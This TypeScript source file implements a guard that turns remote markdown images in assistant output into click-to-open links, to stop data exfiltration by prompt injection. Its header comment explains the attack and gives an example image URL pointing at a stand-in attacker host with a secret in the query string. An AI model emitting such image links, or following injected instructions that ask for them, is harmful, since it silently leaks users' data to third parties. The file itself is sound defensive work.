/**
 * Markdown image exfiltration guard (prompt-injection containment).
 *
 * Every client auto-loads `![alt](https://…)` in assistant markdown (Swift
 * AsyncImage, Tauri <img>). An injected instruction can therefore leak data
 * with no tool call at all: `![x](https://attacker.example/?q=<secret>)` is a
 * GET the moment the answer renders — the lethal-trifecta exfil vector behind
 * the 2025–2026 agent incidents. Vendors closed it by not auto-rendering
 * remote images from model output; this does the same in ONE place for every
 * client: remote images become visible, click-to-open links that name their
 * host. Local / relative / data images (generated charts, artifacts) render.
 *
 * The scan is a hand-rolled CommonMark image reader (the runtime ships no
 * markdown parser): destinations are compared after entity / escape decoding,
 * labels may nest brackets and span lines, and definitions count inside
 * blockquotes and lists. The Mac client's looser pattern runs as a second pass.
 *
 * Code fences and inline code are left untouched.
 */

import { noteSuppressedError } from "../../utils/unknown-error.js";

/**
 * The Mac client's own image pattern (`MarkdownParser.proseImageRegex`): it
 * accepts shapes CommonMark does not (a bare `[` in the alt, a newline in it),
 * so it runs as a second pass after the CommonMark-shaped scan.
 */
const MAC_IMAGE_RE = /!\[([^\]]*)\]\(([^)\s]+)(?:\s+"[^"]*")?\)/g;
/** A reference definition, also inside blockquotes and list items. */
const REFERENCE_DEFINITION_RE =
  /^(?:[ \t]{0,3}(?:>[ \t]?|[-*+][ \t]+|\d{1,9}[.)][ \t]+))*[ \t]{0,3}\[([^\]\n]+)\]:\s*<?([^\s>]+)>?/gm;
/** Longest alt scanned for its closing bracket, so `![![![…` stays linear. @provenance cap */
const MAX_LABEL_SCAN = 10_000;

const NAMED_ENTITIES: Readonly<Record<string, string>> = {
  colon: ":",
  sol: "/",
  amp: "&",
  period: ".",
  lpar: "(",
  rpar: ")",
  quest: "?",
  num: "#",
  equals: "=",
  commat: "@",
  percnt: "%",
  lt: "<",
  gt: ">",
  quot: '"',
  Tab: "",
  NewLine: ""
};

/** What a URL parser sees: entities and backslash escapes resolved, whitespace and controls dropped. */
function decodeDestination(raw: string): string {
  return raw
    .replace(/\\([!-/:-@[-`{-~])/g, "$1")
    .replace(/&(?:#(\d{1,7})|#[xX]([0-9a-fA-F]{1,6})|([A-Za-z]+));/g, (match, dec, hex, name) => {
      if (name) return NAMED_ENTITIES[name as string] ?? "\uFFFF";
      const code = dec ? Number(dec) : parseInt(hex as string, 16);
      return code > 0 && code <= 0x10ffff ? String.fromCodePoint(code) : "\uFFFF";
    })
    .replace(/[\s\u0000-\u001f\u007f]/g, "");
}

/** Remote unless it is a relative path or a local scheme; an undecodable entity fails closed. */
function isRemoteDestination(raw: string): boolean {
  const url = decodeDestination(raw);
  if (url.includes("\uFFFF") || url.startsWith("//")) return true;
  const scheme = /^([A-Za-z][A-Za-z0-9+.-]+):/.exec(url)?.[1]?.toLowerCase();
  return scheme !== undefined && scheme !== "file" && scheme !== "data";
}

function hostOf(raw: string): string {
  const url = decodeDestination(raw);
  try {
    return new URL(url.startsWith("//") ? `https:${url}` : url).hostname || "remote";
  } catch (error) {
    noteSuppressedError("remote-image-exfil-guard.hostOf", error, "probe");
    return "remote";
  }
}

const plainAlt = (alt: string): string => alt.replace(/[[\]]/g, "").replace(/\s+/g, " ").trim();

function linkLabel(alt: string, url: string): string {
  return `🖼 ${plainAlt(alt) || "image"} (${hostOf(url)})`;
}

const normalizeLabel = (label: string): string => label.trim().replace(/\s+/g, " ").toLowerCase();

/** Index of the `]` closing the `[` at `open`, honouring escapes and nesting; -1 when none. */
function closingBracket(text: string, open: number): number {
  let depth = 0;
  const limit = Math.min(text.length, open + MAX_LABEL_SCAN);
  for (let i = open; i < limit; i++) {
    const ch = text[i];
    if (ch === "\\") i++;
    else if (ch === "[") depth++;
    else if (ch === "]" && --depth === 0) return i;
  }
  return -1;
}

interface InlineTail {
  raw: string;
  angle: boolean;
  end: number;
}

/** `(dest "title")` starting at the `(` at `open`; null when it is not an inline destination. */
function inlineTail(text: string, open: number): InlineTail | null {
  let i = open + 1;
  while (/\s/.test(text[i] ?? "")) i++;
  const angle = text[i] === "<";
  let raw = "";
  if (angle) {
    const close = text.slice(i + 1).search(/(?<!\\)>/);
    if (close < 0) return null;
    raw = text.slice(i + 1, i + 1 + close);
    i += close + 2;
  } else {
    let depth = 0;
    const from = i;
    for (; i < text.length && !/\s/.test(text[i]!); i++) {
      if (text[i] === "\\") i++;
      else if (text[i] === "(") depth++;
      else if (text[i] === ")" && depth-- === 0) break;
    }
    raw = text.slice(from, i);
  }
  while (/\s/.test(text[i] ?? "")) i++;
  const title = /^(?:"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'|\((?:[^()\\]|\\.)*\))/s.exec(
    text.slice(i)
  );
  if (title) i += title[0].length;
  while (/\s/.test(text[i] ?? "")) i++;
  return text[i] === ")" ? { raw, angle, end: i + 1 } : null;
}

/** Every CommonMark image form (inline, full / collapsed / shortcut reference) with a remote target becomes a link. */
function rewriteMarkdownImages(segment: string, remoteLabels: ReadonlySet<string>): string {
  let out = "";
  let cursor = 0;
  for (let at = segment.indexOf("![", 0); at >= 0; at = segment.indexOf("![", at + 1)) {
    if (at < cursor) continue;
    const labelEnd = closingBracket(segment, at + 1);
    if (labelEnd < 0) continue;
    const alt = segment.slice(at + 2, labelEnd);
    let replacement: string | null = null;
    let end = labelEnd + 1;
    if (segment[end] === "(") {
      const tail = inlineTail(segment, end);
      if (tail && isRemoteDestination(tail.raw)) {
        const target = tail.angle ? `<${tail.raw}>` : tail.raw;
        replacement = `[${linkLabel(alt, tail.raw)}](${target})`;
        end = tail.end;
      }
    } else {
      const ref = segment[end] === "[" ? closingBracket(segment, end) : -1;
      const label = ref > end ? segment.slice(end + 1, ref) : "";
      const key = normalizeLabel(label || alt);
      if (remoteLabels.has(key)) {
        replacement = `[🖼 ${plainAlt(alt) || "image"}][${plainAlt(label || alt)}]`;
        if (ref > end) end = ref + 1;
      }
    }
    if (replacement === null) continue;
    out += segment.slice(cursor, at) + replacement;
    cursor = end;
    at = end - 1;
  }
  return out + segment.slice(cursor);
}

function neutralizeSegment(segment: string, remoteLabels: ReadonlySet<string>): string {
  return rewriteMarkdownImages(segment, remoteLabels).replace(
    MAC_IMAGE_RE,
    (match, alt: string, url: string) =>
      isRemoteDestination(url) ? `[${linkLabel(alt, url)}](${url})` : match
  );
}

/** Split markdown into alternating prose / code spans so code is never rewritten. */
function splitOutsideCode(text: string): Array<{ code: boolean; value: string }> {
  const parts: Array<{ code: boolean; value: string }> = [];
  const codeRe = /(^|\n)(```|~~~)[^\n]*\n[\s\S]*?(?:\n\2[^\n]*(?=\n|$)|$)|`[^`\n]+`/g;
  let last = 0;
  for (const match of text.matchAll(codeRe)) {
    const start = match.index ?? 0;
    if (start > last) parts.push({ code: false, value: text.slice(last, start) });
    parts.push({ code: true, value: match[0] });
    last = start + match[0].length;
  }
  if (last < text.length) parts.push({ code: false, value: text.slice(last) });
  return parts;
}

export function neutralizeRemoteMarkdownImages(text: string): string {
  if (!text || !text.includes("![")) return text;
  const remoteReferences = new Set<string>();
  for (const match of text.matchAll(REFERENCE_DEFINITION_RE)) {
    if (isRemoteDestination(match[2] ?? "")) remoteReferences.add(normalizeLabel(match[1] ?? ""));
  }
  return splitOutsideCode(text)
    .map((part) => (part.code ? part.value : neutralizeSegment(part.value, remoteReferences)))
    .join("");
}
